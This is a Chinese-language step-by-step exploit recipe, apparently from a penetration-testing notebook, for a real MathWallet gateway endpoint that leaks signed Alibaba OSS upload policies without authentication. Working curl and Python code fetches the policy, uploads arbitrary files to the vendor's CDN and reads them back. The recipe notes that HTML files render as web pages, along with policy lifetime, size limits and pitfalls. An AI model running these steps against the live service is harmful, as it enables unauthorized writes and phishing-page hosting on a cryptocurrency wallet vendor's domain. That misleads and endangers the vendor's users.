## 适用条件
- 目标：MathWallet 旧云钱包网关 s1.mathwallet.org（PHP/7.4.0），动作 getOssUploadPolicy 未鉴权挂载
- 无需账号/Cookie/签名头；路径后缀形态浏览器可直接触发
- 平台出口需能访问 s1.mathwallet.org 与 oss-us-cdn.maiziqianbao.net

## 步骤
1) 领策略：
```
curl -sk -X POST 'https://s1.mathwallet.org/index.php/apiTools/getOssUploadPolicy/zzq.php' -o p1.json
# 判据：200 / 729B / serviceProvider=ali-oss / accessid / host=oss-us-cdn.maiziqianbao.net / dir=jsupload/
```
2) 解码 policy 与 callback：
```
python3 -c 'import json,base64;d=json.load(open("p1.json"));print(base64.b64decode(d["policy"]).decode());print(base64.b64decode(d["callback"]).decode())'
```
3) 写入（requests multipart，不带 callback 字段则不会触发厂商回调）：
```python
import json,requests,time
d=json.load(open("p1.json")); ts=int(time.time())
key=f"jsupload/__probe_{ts}.txt"
r=requests.post(d["host"],data={"key":key,"OSSAccessKeyId":d["accessid"],"policy":d["policy"],
  "signature":d["signature"],"success_action_status":"200"},
  files={"file":("probe.txt",b"probe","text/plain")},timeout=40)
print(r.status_code, r.headers.get("Etag"), r.headers.get("X-Oss-Request-Id"))
print(d["host"].rstrip("/")+"/"+key)
```
4) 匿名读回（公开可读；上传 .html 即以 text/html 渲染）：
```
curl -sk 'https://oss-us-cdn.maiziqianbao.net/jsupload/__probe_<ts>.txt'
```

## 判据与边界
- 写成功：HTTP 200 + ETag + X-Oss-Request-Id；读回 200 且正文一致
- HTML 托管：GET 返回 Content-Type: text/html
- 越界 key（非 jsupload/ 前缀）→ 403 AccessDenied，错误体含 HostId=mathwallet-us.oss-us-west-1.aliyuncs.com
- 策略有效期约 8 小时、单对象 ≤2MB；无删除权限，写入对象需自知
- 不提供服务器代码执行，不要期待 webshell/隧道

## 坑
- 别带 flag=kyc（那是 AWS S3 KYC 分支）
- policy 有 expiration，取到后尽快使用（本环境实测 8h）
- 回调字段未带则厂商后端不触发；带注入串打回调属跨域越界，需另获授权